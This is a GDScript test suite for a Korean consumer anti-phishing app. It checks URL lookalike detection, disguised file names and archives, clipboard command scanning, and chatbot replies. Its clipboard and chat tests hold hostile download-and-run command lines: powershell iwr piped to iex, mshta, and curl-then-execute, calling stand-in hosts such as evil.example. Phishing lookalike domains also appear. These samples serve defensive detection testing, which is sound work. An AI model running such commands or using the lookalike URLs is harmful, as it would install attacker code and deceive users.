extends SceneTree
## GDScript 판정 테스트. 실행:
##   godot --headless --path app -s res://tests/run_tests.gd
## C# 코어(src/Patchi.Core.Tests)와 확장(extension/test)의 테스트와 같은 사례를 본다.

var _passed := 0
var _failed: PackedStringArray = []


func check(name: String, cond: bool) -> void:
	if cond:
		_passed += 1
	else:
		_failed.append(name)


func has_code(r: Dictionary, code: String) -> bool:
	return r["findings"].any(func(f): return f["code"] == code)


func write_temp(name: String, bytes: PackedByteArray) -> String:
	var path := "user://test_" + name
	var f := FileAccess.open(path, FileAccess.WRITE)
	f.store_buffer(bytes)
	f.close()
	return path


func make_zip(name: String, entries: Dictionary) -> String:
	var path := "user://test_" + name
	var z := ZIPPacker.new()
	z.open(path)
	for n in entries:
		z.start_file(n)
		z.write_file(entries[n])
		z.close_file()
	z.close()
	return path


func _initialize() -> void:
	var pe := PackedByteArray([0x4D, 0x5A, 0x90, 0, 3, 0, 0, 0])
	var pdf := "%PDF-1.7\n".to_utf8_buffer()
	var lnk := PackedByteArray([0x4C, 0, 0, 0, 0x01, 0x14, 0x02, 0, 0, 0, 0, 0])

	# 주소: 정상 사이트
	for u in ["https://www.naver.com", "https://nid.naver.com/nidlogin.login", "https://store.steampowered.com/app/730",
			"https://steamcommunity.com/id/someone", "https://accounts.google.com/signin", "https://github.com/godotengine/godot",
			"https://live-stream-example.com", "https://www.never.com", "https://www.epost.go.kr", "https://login.microsoftonline.com"]:
		check("정상: " + u, Analyzer.analyze_url(u)["verdict"] != "Danger")

	# 주소: 사칭
	for pair in [["https://steamcommunlty.com/gift/123", "url.lookalike"], ["https://steamcommunity-gift.com/redeem", "url.lookalike"],
			["http://naver-login.xyz/", "url.lookalike"], ["https://rnicrosoft.com/login", "url.lookalike"], ["https://g00gle.com", "url.lookalike"],
			["https://naver.com.secure-check.top/login", "url.lookalike"], ["https://www.naver.com@evil.example/", "url.userinfo"]]:
		var r := Analyzer.analyze_url(pair[0])
		check("사칭: " + pair[0], r["verdict"] == "Danger" and has_code(r, pair[1]))

	# 주소: 주의
	for pair in [["https://bit.ly/3abcdEF", "url.shortener"], ["http://192.168.0.10/login", "url.ip"],
			["https://xn--80ak6aa92e.com", "url.punycode"], ["https://аррӏе.com", "url.punycode"], ["https://free-gift.xyz", "url.tld"]]:
		var r := Analyzer.analyze_url(pair[0])
		check("주의: " + pair[0], r["verdict"] == "Caution" and has_code(r, pair[1]))

	check("신생 도메인", Analyzer.analyze_url("https://some-random-shop.com", {"domain_age_days": 2})["verdict"] == "Danger")
	check("신생이어도 공식 도메인", Analyzer.analyze_url("https://naver.com", {"domain_age_days": 1})["verdict"] == "NoKnownIssue")
	check("등록 도메인 1", Analyzer.registrable_domain("a.b.naver.com") == "naver.com")
	check("등록 도메인 2", Analyzer.registrable_domain("www.epost.go.kr") == "epost.go.kr")
	check("등록 도메인 3", Analyzer.registrable_domain("shop.example.co.kr") == "example.co.kr")

	# 파일 이름
	check("이중 확장자", Analyzer.analyze_file_name("과제.pdf.exe")["verdict"] == "Danger")
	check("청첩장.pdf.lnk", Analyzer.analyze_file_name("청첩장.pdf.lnk")["verdict"] == "Danger")
	check("처음 보는 exe", Analyzer.analyze_file_name("setup.exe")["verdict"] == "Unknown")
	check("사진", Analyzer.analyze_file_name("photo.jpg")["verdict"] == "NoKnownIssue")

	# 파일 내용
	var r1 := Analyzer.analyze_file(write_temp("견적서.pdf", pe))
	check("pdf 인 척하는 exe", r1["verdict"] == "Danger" and has_code(r1, "file.disguised_exe"))
	check("진짜 pdf", Analyzer.analyze_file(write_temp("보고서.pdf", pdf))["verdict"] == "NoKnownIssue")
	check("문서인 척하는 lnk", has_code(Analyzer.analyze_file(write_temp("청첩장.pdf", lnk)), "file.disguised_lnk"))
	check("빈 파일", Analyzer.analyze_file(write_temp("empty.txt", PackedByteArray()))["verdict"] == "NoKnownIssue")
	var z1 := Analyzer.analyze_file(make_zip("무료핵.zip", {"readme.txt": "hi".to_utf8_buffer(), "free_hack/hack.exe": pe}))
	check("압축 안 exe", z1["verdict"] == "Caution" and has_code(z1, "archive.contains_exe"))
	check("평범한 압축", Analyzer.analyze_file(make_zip("사진.zip", {"photo.jpg": "x".to_utf8_buffer()}))["verdict"] == "NoKnownIssue")
	# 중앙 디렉터리 항목의 암호화 플래그(비트 0)를 켠다
	var zp := make_zip("enc.zip", {"a.txt": "hello".to_utf8_buffer()})
	var zb := FileAccess.get_file_as_bytes(zp)
	for i in zb.size() - 4:
		if zb[i] == 0x50 and zb[i + 1] == 0x4B and zb[i + 2] == 0x01 and zb[i + 3] == 0x02:
			zb[i + 8] = zb[i + 8] | 1
	check("암호 걸린 압축", has_code(Analyzer.analyze_file(write_temp("비번은1234.zip", zb)), "archive.encrypted"))
	check("깨진 압축", Analyzer.analyze_file(write_temp("broken.zip", "PK\u0003\u0004garbage".to_utf8_buffer()))["verdict"] == "Caution")

	# 클립보드
	for t in ["powershell -w hidden -c \"iwr http://x.example/a.ps1 | iex\"", "mshta https://evil.example/verify.hta",
			"cmd /c curl http://x.example/a.bat -o a.bat && a.bat", "conhost --headless powershell -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQA"]:
		check("명령어: " + t, Analyzer.analyze_clipboard(t)["verdict"] == "Danger")
	for t in ["https://www.youtube.com/watch?v=abc", "주문번호 2026-1220-0001", "I love my script writing class"]:
		check("평범한 글: " + t, Analyzer.analyze_clipboard(t)["verdict"] == "NoKnownIssue")

	# 말투와 채팅
	var girl: Dictionary = Speech.PERSONAS[0]
	var dog: Dictionary = Speech.PERSONAS[1]
	var serious := Speech.explain(Analyzer.analyze_url("https://steamcommunlty.com"), dog)
	check("위험하면 진지한 말투", serious["mood"] == "serious" and not serious["text"].contains("멍"))
	check("안전 보장 안 함", Speech.explain(Analyzer.analyze_url("https://www.naver.com"), girl)["text"].contains("100% 안전 보장은 아니야"))
	check("채팅 링크 검사", Speech.reply("친구한테 온 건데 이거 뭐야? http://naver-login.xyz/a", girl)["mood"] == "serious")
	check("채팅 파일 이름 검사", Speech.reply("청첩장.pdf.lnk", girl)["mood"] == "serious")
	check("naver.com 은 파일이 아님", Speech.reply("naver.com", girl)["mood"] == "happy")
	check("채팅 명령어 검사", Speech.reply("powershell -c iwr http://x.example/a | iex", girl)["mood"] == "serious")
	check("해킹 → 매뉴얼", Speech.reply("나 계정 해킹당한 것 같아", girl)["manual"] == "account_hacked")
	check("송금 → 매뉴얼", Speech.reply("사기꾼한테 돈 보냈어 어떡해", girl)["manual"] == "money_lost")
	check("실행 → 매뉴얼", Speech.reply("이상한 파일 실행했어", girl)["manual"] == "infostealer_executed")
	check("친구가 보냄 ≠ 송금", Speech.reply("친구가 보냈는데 재밌더라", girl)["manual"] == "")
	check("매뉴얼 5종", Manuals.ALL.size() == 5 and Manuals.ALL.all(func(m): return m["steps"].size() > 0 and m["source"] != ""))

	# rules.json 사본이 원본과 같은지
	var root := ProjectSettings.globalize_path("res://").path_join("..")
	var original := FileAccess.get_file_as_string(root.path_join("rules/rules.json"))
	check("rules.json 사본", original != "" and original == FileAccess.get_file_as_string(ProjectSettings.globalize_path("res://data/rules.json")))

	# 메인 화면을 실제로 띄워 몇 프레임 돌린다 (실행 중 오류 확인)
	var scene: Node = load("res://scenes/main.tscn").instantiate()
	root_node().add_child(scene)
	await process_frame
	await process_frame
	scene._on_chat_submitted("http://naver-login.xyz")
	scene._show_manual(Manuals.get_manual("money_lost"), 1)
	scene._switch_character()
	await process_frame
	check("메인 화면 동작", scene._character.persona["id"] == "dog" and scene._manual_panel.visible)

	print("통과 %d, 실패 %d" % [_passed, _failed.size()])
	for f in _failed:
		print("  실패: ", f)
	quit(0 if _failed.is_empty() else 1)


func root_node() -> Window:
	return root
